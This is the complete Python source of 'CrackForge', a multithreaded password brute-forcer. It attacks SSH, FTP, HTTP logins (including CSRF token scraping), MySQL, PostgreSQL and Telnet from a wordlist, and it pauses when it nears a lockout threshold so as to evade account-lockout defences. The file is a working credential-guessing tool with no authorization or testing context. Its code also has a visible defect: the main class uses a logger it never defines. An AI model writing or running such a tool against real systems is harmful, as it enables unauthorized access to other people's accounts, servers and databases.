
"""
CrackForge - Multi-Protocol Brute-Forcer
"""

import argparse
import sys
import os
import socket
import threading
import queue
import time
import logging
import re
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Optional
from dataclasses import dataclass
from abc import ABC, abstractmethod

try:
    import paramiko
except ImportError:
    paramiko = None
try:
    import ftplib
except ImportError:
    ftplib = None
try:
    import requests
except ImportError:
    requests = None
try:
    import pymysql
except ImportError:
    pymysql = None
try:
    import psycopg2
except ImportError:
    psycopg2 = None


@dataclass
class BruteConfig:
    target: str
    port: int
    username: str
    wordlist: str
    threads: int = 10
    timeout: int = 5
    delay: float = 0.0
    lockout_threshold: int = 0
    lockout_delay: int = 60
    output_file: str = ""
    verbose: bool = False
    protocol: str = "ssh"


class BruteForceModule(ABC):
    def __init__(self, config: BruteConfig):
        self.config = config
        self.logger = logging.getLogger(self.__class__.__name__)
        self.attempt_count = 0
        self.failure_count = 0
        self.lockout_active = False
        self.found = threading.Event()

    @abstractmethod
    def try_login(self, password: str) -> bool:
        pass

    def handle_lockout(self):
        if self.config.lockout_threshold > 0:
            self.failure_count += 1
            if self.failure_count >= self.config.lockout_threshold:
                self.logger.warning("Lockout threshold reached. Pausing %ds...",
                                    self.config.lockout_delay)
                self.lockout_active = True
                time.sleep(self.config.lockout_delay)
                self.failure_count = 0
                self.lockout_active = False

    def attempt(self, password: str) -> Optional[str]:
        if self.found.is_set():
            return None
        if self.lockout_active:
            time.sleep(1)
            return None

        self.attempt_count += 1
        password = password.strip()

        if self.config.verbose and self.attempt_count % 100 == 0:
            self.logger.info("Attempt %d: %s", self.attempt_count, password)

        try:
            if self.try_login(password):
                self.found.set()
                return password
        except Exception as e:
            self.logger.debug("Error on '%s': %s", password, e)
            self.handle_lockout()

        if self.config.delay > 0:
            time.sleep(self.config.delay)

        return None


class SSHBrute(BruteForceModule):
    def try_login(self, password: str) -> bool:
        if paramiko is None:
            raise ImportError("paramiko not installed")
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(
                self.config.target,
                port=self.config.port,
                username=self.config.username,
                password=password,
                timeout=self.config.timeout,
                look_for_keys=False,
                allow_agent=False,
            )
            client.close()
            return True
        except paramiko.AuthenticationException:
            return False
        except (socket.timeout, OSError, paramiko.SSHException):
            return False

class FTPBrute(BruteForceModule):
    def try_login(self, password: str) -> bool:
        try:
            ftp = ftplib.FTP()
            ftp.connect(self.config.target, self.config.port, timeout=self.config.timeout)
            ftp.login(self.config.username, password)
            ftp.quit()
            return True
        except ftplib.error_perm:
            return False
        except (socket.timeout, EOFError, OSError):
            return False


class HTTPBrute(BruteForceModule):
    def __init__(self, config: BruteConfig):
        super().__init__(config)
        self.login_url = ""
        self.username_field = "username"
        self.password_field = "password"
        self.fail_string = ""
        self.success_string = ""
        self.auth_type = "form"
        self.csrf_url = ""
        self.csrf_field = ""
        self.csrf_regex = ""
        self.session = requests.Session() if requests else None

    def _get_csrf(self) -> str:
        if not self.csrf_regex:
            return ""
        try:
            url = self.csrf_url or self.login_url
            r = self.session.get(url, timeout=self.config.timeout)
            match = re.search(self.csrf_regex, r.text)
            if match:
                return match.group(1)
        except (requests.RequestException, re.error):
            pass
        return ""

    def try_login(self, password: str) -> bool:
        if requests is None:
            raise ImportError("requests not installed")
        try:
            if self.auth_type == "basic":
                r = requests.get(
                    "https://%s:%d" % (self.config.target, self.config.port),
                    auth=(self.config.username, password),
                    timeout=self.config.timeout
                )
                return r.status_code == 200

            elif self.auth_type == "json":
                r = requests.post(
                    self.login_url,
                    json={"username": self.config.username, "password": password},
                    timeout=self.config.timeout
                )
                if self.success_string:
                    return self.success_string in r.text
                if self.fail_string:
                    return self.fail_string not in r.text
                return r.status_code == 200

            else:
                data = {self.username_field: self.config.username,
                        self.password_field: password}
                if self.csrf_field and self.csrf_regex:
                    data[self.csrf_field] = self._get_csrf()
                r = self.session.post(self.login_url, data=data, timeout=self.config.timeout)
                if self.success_string:
                    return self.success_string in r.text
                if self.fail_string:
                    return self.fail_string not in r.text
                return r.status_code == 200

        except requests.RequestException:
            return False


class MySQLBrute(BruteForceModule):
    def try_login(self, password: str) -> bool:
        if pymysql is None:
            raise ImportError("pymysql not installed")
        try:
            conn = pymysql.connect(
                host=self.config.target,
                port=self.config.port,
                user=self.config.username,
                password=password,
                connect_timeout=self.config.timeout
            )
            conn.close()
            return True
        except pymysql.err.OperationalError as e:
            if "Access denied" in str(e):
                return False
            raise


class PostgresBrute(BruteForceModule):
    def try_login(self, password: str) -> bool:
        if psycopg2 is None:
            raise ImportError("psycopg2 not installed")
        try:
            conn = psycopg2.connect(
                host=self.config.target,
                port=self.config.port,
                user=self.config.username,
                password=password,
                connect_timeout=self.config.timeout
            )
            conn.close()
            return True
        except psycopg2.OperationalError as e:
            if "password authentication failed" in str(e) or "no password" in str(e).lower():
                return False
            raise


class TelnetBrute(BruteForceModule):
    def try_login(self, password: str) -> bool:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(self.config.timeout)
            sock.connect((self.config.target, self.config.port))
            data = b""
            while True:
                chunk = sock.recv(1024)
                if not chunk:
                    break
                data += chunk
                if b"login:" in data.lower() or b"username:" in data.lower():
                    sock.send(("%s\n" % self.config.username).encode())
                    data = b""
                elif b"password:" in data.lower():
                    sock.send(("%s\n" % password).encode())
                    time.sleep(0.5)
                    resp = sock.recv(1024)
                    sock.close()
                    return b"incorrect" not in resp.lower() and b"failed" not in resp.lower()
            sock.close()
            return False
        except Exception:
            return False


class BruteForcer:
    PROTOCOLS = {
        "ssh": (SSHBrute, 22),
        "ftp": (FTPBrute, 21),
        "http": (HTTPBrute, 80),
        "https": (HTTPBrute, 443),
        "mysql": (MySQLBrute, 3306),
        "postgres": (PostgresBrute, 5432),
        "telnet": (TelnetBrute, 23),
    }

    def __init__(self, config: BruteConfig):
        self.config = config
        self.setup_logging()

        if config.protocol not in self.PROTOCOLS:
            sys.exit("Unsupported protocol: %s" % config.protocol)

        mod_class, default_port = self.PROTOCOLS[config.protocol]
        if config.port == 0:
            config.port = default_port

        self.module = mod_class(config)

        if not os.path.isfile(config.wordlist):
            sys.exit("Wordlist not found: %s" % config.wordlist)

        with open(config.wordlist, "r", errors="ignore") as f:
            self.passwords = [line.strip() for line in f if line.strip()]

        if not self.passwords:
            sys.exit("Wordlist is empty")

    def setup_logging(self):
        level = logging.DEBUG if self.config.verbose else logging.INFO
        logging.basicConfig(
            level=level,
            format="%(asctime)s [%(levelname)s] %(message)s",
            datefmt="%H:%M:%S"
        )
        if self.config.output_file:
            fh = logging.FileHandler(self.config.output_file)
            fh.setLevel(level)
            logging.getLogger().addHandler(fh)

    def worker(self, password: str) -> Optional[str]:
        return self.module.attempt(password)

    def run(self):
        total = len(self.passwords)
        self.logger.info("Starting %s brute-force on %s:%d",
                         self.config.protocol.upper(),
                         self.config.target,
                         self.config.port)
        self.logger.info("Username: %s | Passwords: %d | Threads: %d",
                         self.config.username, total, self.config.threads)

        start = time.time()
        found = None

        try:
            with ThreadPoolExecutor(max_workers=self.config.threads) as ex:
                fmap = {ex.submit(self.worker, pwd): pwd for pwd in self.passwords}
                for future in as_completed(fmap):
                    result = future.result()
                    if result:
                        found = result
                        for f in fmap:
                            f.cancel()
                        break
        except KeyboardInterrupt:
            self.logger.info("Interrupted by user")

        elapsed = time.time() - start
        self.logger.info("Completed in %.2fs — %d attempts", elapsed, self.module.attempt_count)

        if found:
            line = "=" * 50
            print("\n%s\n  CREDENTIALS FOUND\n%s\n  Target:   %s:%d\n  Protocol: %s\n  Username: %s\n  Password: %s\n%s" %
                  (line, line, self.config.target, self.config.port,
                   self.config.protocol.upper(), self.config.username, found, line))
        else:
            self.logger.info("No valid password found in wordlist")


def main():
    parser = argparse.ArgumentParser(description="CrackForge - Multi-Protocol Brute-Forcer")
    parser.add_argument("-t", "--target", required=True)
    parser.add_argument("-P", "--protocol", required=True,
                        choices=list(BruteForcer.PROTOCOLS.keys()))
    parser.add_argument("-l", "--username", required=True)
    parser.add_argument("-w", "--wordlist", required=True)
    parser.add_argument("-p", "--port", type=int, default=0)
    parser.add_argument("-T", "--threads", type=int, default=10)
    parser.add_argument("--timeout", type=int, default=5)
    parser.add_argument("--delay", type=float, default=0.0)
    parser.add_argument("--lockout-threshold", type=int, default=0)
    parser.add_argument("--lockout-delay", type=int, default=60)
    parser.add_argument("--login-url", default="")
    parser.add_argument("--username-field", default="username")
    parser.add_argument("--password-field", default="password")
    parser.add_argument("--fail-string", default="")
    parser.add_argument("--success-string", default="")
    parser.add_argument("--auth-type", default="form", choices=["form", "basic", "json"])
    parser.add_argument("--csrf-url", default="")
    parser.add_argument("--csrf-field", default="")
    parser.add_argument("--csrf-regex", default="")
    parser.add_argument("-o", "--output", default="")
    parser.add_argument("-v", "--verbose", action="store_true")

    args = parser.parse_args()

    config = BruteConfig(
        target=args.target,
        port=args.port,
        username=args.username,
        wordlist=args.wordlist,
        threads=args.threads,
        timeout=args.timeout,
        delay=args.delay,
        lockout_threshold=args.lockout_threshold,
        lockout_delay=args.lockout_delay,
        output_file=args.output,
        verbose=args.verbose,
        protocol=args.protocol,
    )

    forcer = BruteForcer(config)

    if config.protocol in ("http", "https") and isinstance(forcer.module, HTTPBrute):
        forcer.module.login_url = args.login_url
        forcer.module.username_field = args.username_field
        forcer.module.password_field = args.password_field
        forcer.module.fail_string = args.fail_string
        forcer.module.success_string = args.success_string
        forcer.module.auth_type = args.auth_type
        forcer.module.csrf_url = args.csrf_url
        forcer.module.csrf_field = args.csrf_field
        forcer.module.csrf_regex = args.csrf_regex

    forcer.run()


if __name__ == "__main__":
    main()
